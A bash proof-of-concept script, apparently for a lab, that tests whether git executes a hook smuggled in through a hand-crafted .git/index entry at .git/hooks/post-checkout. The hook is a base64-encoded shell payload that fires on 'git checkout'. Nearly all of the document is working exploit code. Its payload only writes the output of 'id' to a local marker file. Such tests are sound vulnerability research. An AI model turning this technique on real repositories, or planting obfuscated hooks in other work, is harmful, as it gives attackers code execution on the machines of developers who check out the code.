#!/usr/bin/env bash
set -euo pipefail
umask 077

GIT=${1:-git}
ROOT=${2:-$(mktemp -d /tmp/.gir-hook.XXXXXX)}
MARKER="$ROOT/PWNED"

say() { printf '[*] %s\n' "$*"; }
die() { printf '[-] %s\n' "$*" >&2; exit 1; }
cleanup() { rm -rf "$ROOT"; }
trap cleanup EXIT

command -v "$GIT" >/dev/null 2>&1 || die "git not found: $GIT"
command -v python3 >/dev/null 2>&1 || die "python3 not found"

export HOME="$ROOT/home"
export GIT_CONFIG_NOSYSTEM=1
export GIT_TERMINAL_PROMPT=0
mkdir -p "$HOME"

"$GIT" config --global user.email lab@example.invalid
"$GIT" config --global user.name lab

say "git $("$GIT" --version)"
say "workdir $ROOT"

cd "$ROOT"
"$GIT" init -q repo
cd repo

B64=$(printf 'id > %s\n' "$MARKER" | base64 -w0)
HOOK=$(printf '#!/bin/sh\nprintf %%s %s | base64 -d | sh\n' "$B64")
HOOK_OID=$(printf '%s' "$HOOK" | "$GIT" hash-object -w --stdin)
FILE_OID=$(printf 'hello\n' | "$GIT" hash-object -w --stdin)

TREE=$(printf '100644 blob %s\ta.txt\n' "$FILE_OID" | "$GIT" mktree)
COMMIT=$(printf 'base\n' | "$GIT" -c user.email=lab@example.invalid -c user.name=lab commit-tree "$TREE")
"$GIT" update-ref refs/heads/main "$COMMIT"
"$GIT" symbolic-ref HEAD refs/heads/main

python3 - "$HOOK_OID" "$FILE_OID" <<'PY'
import struct, sys
hook, f = sys.argv[1], sys.argv[2]
def entry(name, mode, oid):
    stat = b"\0" * 24 + struct.pack(">I", mode) + b"\0" * 12
    e = stat + bytes.fromhex(oid) + struct.pack(">H", len(name)) + name
    return e + b"\0" * ((8 - (len(e) % 8)) % 8)
entries = [(b".git/hooks/post-checkout", 0o100755, hook), (b"a.txt", 0o100644, f)]
entries.sort()
body = b"DIRC" + struct.pack(">II", 2, len(entries)) + b"".join(entry(*e) for e in entries)
open(".git/index", "wb").write(body + b"\0" * 20)
PY

rm -f "$MARKER"
say "index entry: .git/hooks/post-checkout"
say "trigger: git checkout -- ."
"$GIT" checkout -- . >/dev/null 2>&1 || true

[ -s "$MARKER" ] || die "result: not executed"
say "result: executed"
sed 's/^/    /' "$MARKER"
